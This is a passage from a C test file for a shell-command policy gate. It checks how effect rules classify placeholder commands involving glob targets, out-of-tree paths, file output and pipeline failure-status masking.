  CHECK(sg_gate_set_effect_rules(gate, batch, 3) == SG_OK);
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 843);
  fields.fields = "11:./a.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  rule.first.minimum_fields = 2;
  rule.first.maximum_fields = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.minimum_fields = 1;
  const sg_effect_operand_bytes_t spelling = model.source_spelling;
  model.source_spelling = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  model.source_spelling = spelling;
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_REQUIRE;
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 843);
  rule.first.maximum_fields = SIZE_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(shell_dep_graph_parse(glob, sizeof glob - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN && retained.rule_id == 840);
  model.source_spelling = (sg_effect_operand_bytes_t){0};
  model.literal_fallback = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "catalog_fixture explicit tail", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.minimum_fields = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "catalog_fixture explicit tail", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        840);
  rule.first.minimum_fields = 1;
  model.source_spelling =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  model.literal_fallback =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  fields.fields = NULL;
  check_source_fields(gate, "exit 0; catalog_fixture ./*.fixture tail", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "probe && catalog_fixture ./*.fixture tail", buffer,
                      bytes, SG_EFFECT_MATCH, 840);
  const char pair[] =
      "catalog_fixture ./*.fixture tail; catalog_fixture ./*.fixture tail";
  fields.use_later = true;
  fields.fields = "11:./a.fixture,";
  fields.later_fields = NULL;
  calls = fields.calls;
  check_source_fields(gate, pair, buffer, bytes, SG_EFFECT_MATCH, 840);
  CHECK(fields.calls == calls + 2);
  fields.use_later = false;
  /* An empty field is one argument. This property does not certify that
   * its bytes denote any valid filename. */
  rule.first.minimum_fields = rule.first.maximum_fields = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  fields.fields = "0:,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.fields = NULL;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 840);
  char raw[] = "./*.fixture";
  char literal[] = "./*.fixture";
  model.source_spelling = (sg_effect_operand_bytes_t){raw, sizeof raw - 1u};
  model.literal_fallback =
      (sg_effect_operand_bytes_t){literal, sizeof literal - 1u};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  raw[2] = literal[2] = '?';
  fields.fields = "11:./*.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 840);
  fields.fields = "11:./a.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  model.source_spelling =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  model.literal_fallback =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  st_policy_t *combined_shape = command_policy("catalog_fixture -- * tail");
  sg_effect_operand_model_t placement = {.shape_policy = combined_shape,
                                         .command =
                                             OPERAND_TEXT("catalog_fixture"),
                                         .argument = 2};
  sg_effect_rule_t combined[] = {rule, rule};
  combined[0].first.operand_model = &placement;
  combined[0].first.owner_policy = combined_shape;
  combined[0].first.kind = SG_EFFECT_COMMAND_ARG_IS_DATA;
  combined[0].first.argument_marker = "--";
  combined[0].first.argument_marker_length = 2;
  model.shape_policy = combined_shape;
  model.argument = 2;
  combined[1].first.owner_policy = combined_shape;
  combined[1].id = 844;
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_source_fields(gate, "catalog_fixture -- ./*.fixture tail", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  fields.fields = "11:./*.fixture,";
  check_source_fields(gate, "catalog_fixture -- ./*.fixture tail", buffer,
                      bytes, SG_EFFECT_UNKNOWN, 844);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(combined_shape);
  st_policy_free(shape);
}

static void test_declared_guarded_glob_targets(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_GLOBS) == SG_OK);
  /* The inert command's grammar takes only targets after its terminator,
   * including zero, so the effect checks own the nonempty obligation. */
  st_policy_t *shape = command_policy("clean_fixture --");
  add_command_pattern(shape, "clean_fixture -- *");
  add_command_pattern(shape, "clean_fixture -- * *");
  add_command_pattern(shape, "clean_fixture -- * * *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t targets = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("clean_fixture"),
      .argument = 2,
  };
  sg_effect_operand_model_t glob_word = targets;
  glob_word.source_spelling =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  glob_word.literal_fallback = glob_word.source_spelling;
  sg_effect_rule_t rules[] = {
      {.id = 4885,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_WORD_FIELDS,
                 .minimum_fields = 1,
                 .maximum_fields = SIZE_MAX,
                 .owner_policy = shape,
                 .operand_model = &glob_word}},
      {.id = 4886,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_PATH_TAIL_IN_TREE,
                 .path = "/project",
                 .path_length = sizeof("/project") - 1u,
                 .owner_policy = shape,
                 .operand_model = &targets}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  const char glob[] = "clean_fixture -- ./*.fixture";
  const char outside[] =
      "clean_fixture -- ./*.fixture /project-other/b.fixture";
  const char extra_inside[] = "clean_fixture -- ./*.fixture ./b.fixture";
  check(gate, glob, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4885);

  glob_fields_fixture_t fields = {.fields = "11:./a.fixture,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_fixture_glob, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(160);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(fields.calls == 1 && result.verdict == SG_VERDICT_ALLOW);
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(fields.calls == 2 && result.verdict == SG_VERDICT_ALLOW);
  check_source_fields(gate, outside, buffer, bytes, SG_EFFECT_MATCH, 4886);
  CHECK(fields.calls == 3);

  /* The same bytes could denote either a real name or an unexpanded
   * pattern. A lexical in-tree match cannot decide which happened. */
  fields.fields = "11:./*.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 4885);
  check_source_fields(gate, outside, buffer, bytes, SG_EFFECT_MATCH, 4886);
  CHECK(sg_gate_set_effect_rules(gate, rules + 1, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);

  fields.fields = NULL;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 4885);
  check_source_fields(gate, extra_inside, buffer, bytes, SG_EFFECT_MATCH, 4885);
  fields.unresolved = true;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 4885);
  unsigned calls = fields.calls;
  check_source_fields(gate, "clean_fixture -- './*.fixture'", buffer, bytes,
                      SG_EFFECT_UNKNOWN, 4885);
  CHECK(fields.calls == calls);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(shape);
}

static void test_static_effect_argument_shape(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *selector = command_policy("echo *");
  sg_effect_rule_t rule = {
      .id = 704,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_FILE_OUTPUT, .owner_policy = selector}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "echo ''\"\" >out", SG_EFFECT_MATCH, SG_VERDICT_DENY, 704);
  check(gate, "echo $'' >out", SG_EFFECT_MATCH, SG_VERDICT_DENY, 704);
  check(gate, "echo >out", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "echo 'tag=~' >out", SG_EFFECT_MATCH, SG_VERDICT_DENY, 704);
  check(gate, "echo tag=~ >out", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(selector);
}

static sg_gate_t *pipeline_failure_gate(st_policy_t **commands) {
  *commands = command_policy("false");
  add_command_pattern(*commands, "true");
  add_command_pattern(*commands, "worker");
  add_command_pattern(*commands, "peer");
  add_command_pattern(*commands, "proceed");
  add_command_pattern(*commands, "exit 0");
  add_command_pattern(*commands, "command -- worker");
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, *commands, SG_VERDICT_ALLOW) ==
        SG_OK);
  return gate;
}

static sg_effect_rule_t pipeline_failure_rule(const st_policy_t *selector,
                                              sg_verdict_t verdict,
                                              uint64_t id) {
  return (sg_effect_rule_t){
      .id = id,
      .outcome = verdict,
      .action = SG_EFFECT_REQUIRE_PIPE_FAILURE_STATUS,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = selector}};
}

static void test_pipe_failure_different_tail_status(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("false");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1900);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t got = check(gate, "false | [[ a == a ]]",
                                 SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 1900);
  CHECK(!strncmp(graph.nodes[got.first_owner].cmd.tokens[0], "false", 5));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 1900);
  check(gate, "false | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false | [[ -e receipt && -f artifact ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1900);
  check(gate, "false | [[ -e fixture ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        1900);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_either_result_builtin(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("test -e present");
  CHECK(sg_gate_add_policy_borrowed(gate, subject, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1903);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "test -e present | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1903);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 1903);
  check(gate, "[[ a == a ]] | test -e present", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_opaque_returns(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("worker");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1901);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "worker | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        1901);
  check(gate, "[[ a == a ]] | worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        1901);
  check(gate, "! worker | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "worker | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_list_and_reachability(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("false");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1902);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "false | [[ a != a ]] || proceed", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false; [[ a == a ]] | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  /* The current producer does not certify these unreachable run
   * shapes. An uncertified member remains unproved at the gate. */
  check(gate, "exit 0; false | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1902);
  check(gate, "if [[ a != a ]]; then false | [[ a == a ]]; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 1902);
  check(gate, "if false | [[ a == a ]]; then proceed; fi", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1902);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_unknown_model(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("worker");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1903);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "worker | peer", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 1903);
  check(gate, "worker; peer | proceed", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "peer | proceed", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_setup_not_return(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rule =
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 1904);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1904);
  check(gate, ">receipt | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_failure_installation_shape(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rule =
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 1905);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t bad = rule;
  bad.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 1905);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_failure_policy_identity(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *false_subject = command_policy("false");
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(false_subject, SG_VERDICT_REVIEW, 1906),
      pipeline_failure_rule(worker, SG_VERDICT_DENY, 1907),
      pipeline_failure_rule(false_subject, SG_VERDICT_NEEDS_REASON, 1908),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "false | [[ a == a ]]; worker | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1907);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 1907);
  check(gate, "false | [[ a == a ]]; [[ a == a ]] | worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_NEEDS_REASON, 1908);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 1908);
  sg_gate_free(gate);
  st_policy_free(false_subject);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_pipe_failure_repeated_scope(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *worker = command_policy("worker");
  st_policy_t *false_subject = command_policy("false");
  enum { RULES = 42 };
  sg_effect_rule_t rules[RULES];
  for (size_t j = 0; j < RULES; ++j)
    rules[j] = pipeline_failure_rule(j < RULES - 2 ? worker : false_subject,
                                     SG_VERDICT_DENY, 2300 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, RULES) == SG_OK);
  check(gate, "false | [[ a == a ]]; [[ a == a ]] | worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2300 + RULES - 2);
  check(gate, "worker | [[ a == a ]]; false | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2300);
  check(gate, "[[ a == a ]] | worker; false | [[ a != a ]]", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(false_subject);
  st_policy_free(commands);
}

static void test_pipe_failure_wrapped_member(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("command -- worker");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1909);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "command -- worker | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1909);
  check(gate, "[[ a == a ]] | command -- worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "worker | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_failure_not_byteflow(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("false");
  sg_effect_rule_t rule = pipeline_failure_rule(subject, SG_VERDICT_DENY, 1910);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "false >receipt | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1910);
  check(gate, "false >receipt |& [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static sg_effect_rule_t pipeline_setup_failure_rule(const st_policy_t *selector,
                                                    sg_verdict_t verdict,
                                                    uint64_t id) {
  sg_effect_rule_t rule = pipeline_failure_rule(selector, verdict, id);
  rule.action = SG_EFFECT_REQUIRE_PIPE_SETUP_FAILURE_STATUS;
  return rule;
}

static void test_pipe_setup_failure_preservation(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("true");
  sg_effect_rule_t rule =
      pipeline_setup_failure_rule(subject, SG_VERDICT_DENY, 2801);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t got = check(gate, "true <fixture | [[ a == a ]]",
                                 SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 2801);
  CHECK(!strncmp(graph.nodes[got.first_owner].cmd.tokens[0], "true", 4));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 2801);
  check(gate, "[[ a == a ]] | true <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | true <fixture", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2801);
  check(gate, "true | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_scope_separation(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 2802),
      pipeline_setup_failure_rule(commands, SG_VERDICT_REVIEW, 2803),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 2803);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 2802);
  check(gate, "false <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2802);
  rules[0].outcome = SG_VERDICT_REVIEW;
  rules[1].outcome = SG_VERDICT_DENY;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        2802);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_unsupported_direct(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("worker");
  sg_effect_rule_t rule =
      pipeline_setup_failure_rule(subject, SG_VERDICT_DENY, 2804);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "worker <fixture | peer", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        2804);
  check(gate, "peer | worker <fixture", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        2804);
  check(gate, "worker | peer <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "worker | peer", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "worker <fixture; peer | proceed", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_keeps_byteflow_distinct(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rule =
      pipeline_setup_failure_rule(commands, SG_VERDICT_DENY, 2805);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true >receipt | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2805);
  check(gate, "true >receipt |& [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, ">receipt | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true <fixture | [[ a != a ]] || proceed", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_reuses_ranked_projection(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *other = command_policy("peer");
  enum { RULES = 36 };
  sg_effect_rule_t rules[RULES];
  for (size_t j = 0; j < RULES; ++j)
    rules[j] = pipeline_setup_failure_rule(j < RULES - 1 ? other : commands,
                                           SG_VERDICT_DENY, 2900 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, RULES) == SG_OK);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2900 + RULES - 1);
  check(gate, "true <fixture | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "peer <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2900);
  sg_gate_free(gate);
  st_policy_free(other);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_installation(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rule =
      pipeline_setup_failure_rule(commands, SG_VERDICT_DENY, 2806);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t bad = rule;
  bad.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2806);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_setup_failure_opaque_wrapper(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("command -- worker");
  sg_effect_rule_t rule =
      pipeline_setup_failure_rule(subject, SG_VERDICT_DENY, 2807);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "command -- worker <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2807);
  check(gate, "[[ a == a ]] | command -- worker <fixture", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "! [[ a == a ]] | command -- worker <fixture", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 2807);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static sg_effect_rule_t pipeline_masking_proof_rule(const st_policy_t *selector,
                                                    sg_verdict_t verdict,
                                                    uint64_t id, bool setup) {
  sg_effect_rule_t rule = pipeline_failure_rule(selector, verdict, id);
  rule.action = setup ? SG_EFFECT_DENY_IF_PIPE_SETUP_FAILURE_MASKED
                      : SG_EFFECT_DENY_IF_PIPE_FAILURE_MASKED;
  return rule;
}

static void test_pipe_proved_raw_masking(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("false");
  sg_effect_rule_t rule =
      pipeline_masking_proof_rule(subject, SG_VERDICT_DENY, 3100, false);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 3100);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 3100);
  check(gate, "false | [[ -e receipt && -f artifact ]]", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "false | [[ -e probe ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! false | [[ a != a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 3100);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_proved_setup_masking(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("true");
  sg_effect_rule_t rule =
      pipeline_masking_proof_rule(subject, SG_VERDICT_DENY, 3101, true);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        3101);
  check(gate, "[[ a == a ]] | true <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | true <fixture", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 3101);
